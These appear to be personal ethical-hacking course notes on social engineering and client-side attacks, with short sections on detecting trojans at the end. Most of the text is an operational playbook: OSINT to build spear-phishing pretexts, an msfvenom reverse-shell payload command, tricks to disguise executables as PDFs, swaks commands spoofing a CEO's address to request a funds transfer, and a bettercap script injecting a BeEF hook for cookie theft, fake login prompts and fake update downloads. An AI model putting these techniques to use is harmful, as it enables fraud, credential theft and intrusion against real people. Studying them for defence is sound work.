# Gaining Access - Client Side Attacks - Social Engineering

## Introduction to Social Engineering

Social engineering is manipulating people into doing something — running a file, clicking a link, giving up credentials. The vulnerability isn't in software, it's in human behavior.

It's often the most effective attack path because no matter how patched a system is, a person can still be tricked. Phishing is responsible for the majority of real-world breaches.

The process:
1. **Reconnaissance** — gather info about the target
2. **Build a pretext** — create a believable scenario
3. **Deliver the attack** — phishing email, fake site, phone call, etc.
4. **Execute** — get credentials, get malware run, get access

---

## Maltego Basics

Maltego is an OSINT (Open Source Intelligence) tool for mapping relationships between people, organizations, domains, email addresses, social accounts, and more. It visualizes connections as a graph.

```bash
# Launch Maltego
maltego
```

On first launch, register for a free account at `paterva.com`. The Community Edition is free with some limitations.

### Key concepts

- **Entity** — a node in the graph (person, domain, email, IP, etc.)
- **Transform** — an action that discovers new entities related to an existing one (e.g. "find email addresses for this domain")
- **Graph** — the visual map of all discovered connections

Start with a domain, run transforms, and Maltego fills in associated emails, people, subdomains, IP addresses, and more.

---

## Discovering Websites, Links & Social Accounts Associated With Target

### Using Maltego

1. Add a domain entity (e.g. `targetcompany.com`)
2. Right-click → Run Transform → "To Websites [Using Search Engine]"
3. Run more transforms to find subdomains, related domains, and social profiles

### Using theHarvester

`theHarvester` scrapes search engines and public sources for emails, subdomains, IPs, and URLs associated with a domain.

```bash
theHarvester -d targetcompany.com -b google
theHarvester -d targetcompany.com -b all
```

Sources it queries: Google, Bing, LinkedIn, Twitter, Shodan, etc.

---

## Discovering Twitter Friends & Associated Accounts

In Maltego, add a Twitter account entity and run transforms to find:
- Who they follow / who follows them
- Linked email addresses or websites mentioned in their profile
- Other accounts they're associated with

### Manual OSINT on Twitter/X

Search for the target's name, company, or email. Check their public posts for:
- Location data
- Colleagues and relationships
- Work details (company events, team names, project names)
- Personal details (useful for password guessing and pretext building)

---

## Discovering Emails of the Target's Friends

```bash
# theHarvester for emails
theHarvester -d targetcompany.com -b linkedin -l 200

# Hunter.io (web tool) — find all emails for a domain
# https://hunter.io
```

Also check LinkedIn: employees of the target company often list their email format in their profiles, or the company website may list contact emails. Once I know the format (`firstname.lastname@company.com`), I can guess addresses for people I find on LinkedIn.

---

## Analysing The Gathered Info & Building An Attack Strategy

After all the recon, I have:
- Names and roles of employees
- Email addresses
- Social accounts
- Technologies in use (from the website, job postings, LinkedIn)
- Relationships between people

With this, I can:
- Target a specific person (e.g. someone in IT or finance — high-value targets)
- Build a convincing pretext (e.g. pretend to be a vendor they work with)
- Craft a spear phishing email that references real details — their name, their colleague, their project

The more specific the phish, the more convincing. Generic "your account has been compromised" emails get ignored. "Hi [name], regarding the [real project] invoice you discussed with [real colleague's name]..." gets clicked.

---

## Intro to Trojans - Backdooring Any File Type (Images, PDFs, etc.)

A trojan hides a malicious payload inside a seemingly legitimate file. The victim opens a PDF, image, or installer — and my backdoor runs in the background.

### How it works

When the victim opens the file:
1. The legitimate content displays (the PDF opens, the image shows)
2. Simultaneously, the embedded payload executes silently

The victim sees nothing unusual.

---

## Compiling & Changing Trojan's Icon

A backdoor `.exe` with a default Windows icon looks suspicious. Changing it to match the decoy file (a PDF icon, a Word icon, a browser installer) makes it far more convincing.

### Changing the icon with msfvenom

```bash
# Create the payload
msfvenom -p windows/x64/meterpreter/reverse_tcp \
         LHOST=192.168.1.100 LPORT=4444 \
         -f exe -o payload.exe
```

To add an icon, use a tool like **Resource Hacker** (Windows) or embed it during compilation if writing custom code.

For a convincing disguise, pair a changed icon with a filename like `Invoice_2024.pdf.exe` — on Windows, file extensions are hidden by default, so the victim sees `Invoice_2024.pdf`.

---

## Spoofing .exe Extension To Any Extension (jpg, pdf, etc.)

Windows hides known file extensions by default. This means `malware.pdf.exe` appears as `malware.pdf` to most users.

### Using Unicode right-to-left override (RTLO)

The RTLO character (U+202E) reverses text that follows it. So a file named `invoice_‮fdp.exe` displays as `invoice_exe.pdf` in Explorer.

```
Actual filename:  invoice_202E_fdp.exe
Displayed as:     invoice_exe.pdf
```

> This trick is old and many email scanners catch it. But it still works in some contexts.

The better approach is just relying on Windows hiding extensions — `payload.pdf.exe` looks like `payload.pdf` to the victim.

---

## Spoofing Emails - Setting Up an SMTP Server

To send phishing emails, I need a mail server or an SMTP relay.

### Using SendGrid / Mailgun (free tier)

Sign up for a free account and use their SMTP relay to send email. This gives legitimate-looking headers and better deliverability than running my own server.

### Self-hosted SMTP with Postfix

```bash
sudo apt install postfix
# Configure as an internet site during setup
# Edit /etc/postfix/main.cf as needed

# Test sending
echo "Test email" | mail -s "Subject" target@example.com
```

### Using swaks for testing

```bash
sudo apt install swaks

swaks --to target@example.com \
      --from boss@targetcompany.com \
      --server mail.targetcompany.com \
      --body "Please review the attached document." \
      --attach malicious.pdf
```

---

## Email Spoofing - Sending Emails as Any Email Account

Email's `From:` header is just a string — there's no built-in authentication that forces it to be accurate.

```bash
# Using swaks to spoof the sender
swaks --to victim@company.com \
      --from ceo@company.com \
      --header "Subject: Urgent action required" \
      --body "Please transfer the funds immediately."
```

> SPF, DKIM, and DMARC are the defenses. If the target domain has DMARC set to reject/quarantine, spoofed emails will be blocked or flagged. Many organizations still have weak or no DMARC policy, which is why email spoofing is still effective.

---

## Email Spoofing - Spoofing Sender Name

Even with SPF/DKIM in place, I can spoof the display name (the friendly name that appears in the inbox instead of the email address).

```
Display name: Apple Support
Actual address: totally-not-apple@scam.com
```

In an email client: `"Apple Support" <support@somerandoserver.com>`

Most people look at the name, not the address. This is how a huge number of real phishing attacks work.

---

## Email Spoofing - Method 2

### Using an expired or look-alike domain

Register a domain that looks like the target's: `company-support.com`, `companyinc.com`, `cornpany.com` (m → rn). Then send from that domain — technically not spoofed, so SPF/DKIM passes.

Tools like **dnstwist** find potential typosquatting domains:

```bash
pip install dnstwist
dnstwist targetcompany.com
```

---

## BeEF Overview & Basic Hook Method

BeEF (Browser Exploitation Framework) hooks a victim's browser and lets me run commands in it. Once hooked, I can:
- See what the victim is browsing
- Execute JavaScript in their browser
- Steal cookies
- Redirect them to fake pages
- Run exploits against the browser

### Starting BeEF

```bash
sudo beef-xss
# Opens a web UI at http://127.0.0.1:3000/ui/panel
# Default: beef / beef
```

The hook is a JavaScript file. Any page that loads this script hooks the visitor's browser:

```html
<script src="http://MY_IP:3000/hook.js"></script>
```

---

## BeEF - Hooking Targets Using Bettercap

Since I'm already doing a MITM with Bettercap, I can inject the BeEF hook script into every HTTP page the victim loads:

```bash
# In bettercap
set http.proxy.script beef-hook.cap
http.proxy on
arp.spoof on
```

```javascript
// beef-hook.cap (bettercap script)
function onResponse(req, res) {
    if (res.ContentType.indexOf('text/html') == 0) {
        var body = res.ReadBody();
        res.Body = body.replace(
            '</body>',
            '<script src="http://192.168.1.100:3000/hook.js"></script></body>'
        );
    }
}
```

Now every HTTP page the victim loads hooks their browser in BeEF.

---

## BeEF - Running Basic Commands On Target

In the BeEF web UI, I see hooked browsers on the left panel. Click one to interact with it.

Under the **Commands** tab:

- **Browser** → Get Cookie, Get Page Title, Redirect Browser
- **Social Engineering** → Fake Update Notification, Fake Login Page
- **Network** → Port Scanner, Ping Sweep
- **Misc** → Alert Dialog, Replace Videos with Rick Roll

To run a command: click it, configure parameters if needed, click Execute. Results appear under the Module Results tab.

---

## BeEF - Stealing Passwords Using a Fake Login Prompt

One of the most effective BeEF modules:

```
Commands → Social Engineering → Pretty Theft
```

This shows the victim an overlay claiming their session expired and prompts for their credentials. It's styled to match the site they're on (Facebook, Google, etc.). When they type and submit, the credentials appear in BeEF.

---

## BeEF - Hacking Windows 10 Using a Fake Update Prompt

```
Commands → Social Engineering → Fake Notification Bar (Firefox/Chrome)
```

Or:

```
Commands → Social Engineering → Fake Flash Update
```

This tells the victim their browser or Flash needs an update and offers a download button. The download link points to an msfvenom-generated payload hosted on my machine.

When they run the "update", they run my backdoor.

---

## Detecting Trojans Manually

Signs a system might have a trojan:
- Unexpected network connections to unknown IPs
- New processes with random names or no description
- CPU/network usage when the machine is idle

### Manual checks on Windows

```cmd
:: List active network connections with associated processes
netstat -b

:: Check running processes
tasklist

:: Check startup entries
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
```

### On Linux

```bash
# Active connections
ss -tulpn
netstat -tulpn

# Running processes
ps aux

# Check for unusual cron jobs
crontab -l
cat /etc/cron*
```

---

## Detecting Trojans Using a Sandbox

A sandbox runs a suspicious file in an isolated environment and records everything it does:
- Files created/modified/deleted
- Registry changes (Windows)
- Network connections made
- Processes spawned

### Online sandboxes (free)

- **Any.run** — `https://any.run` — interactive sandbox, real-time analysis
- **VirusTotal** — `https://virustotal.com` — scans with 70+ AV engines + basic behavioral analysis
- **Hybrid Analysis** — `https://hybrid-analysis.com` — detailed behavioral reports

Upload the suspicious file, let it run for 60–120 seconds, and read the report.

> Sophisticated malware detects sandbox environments (no user activity, VM fingerprints) and behaves normally until it's on a real machine. But for most threats, sandboxes are very effective.

---


_@kayShahbaaz (kayn0x)_
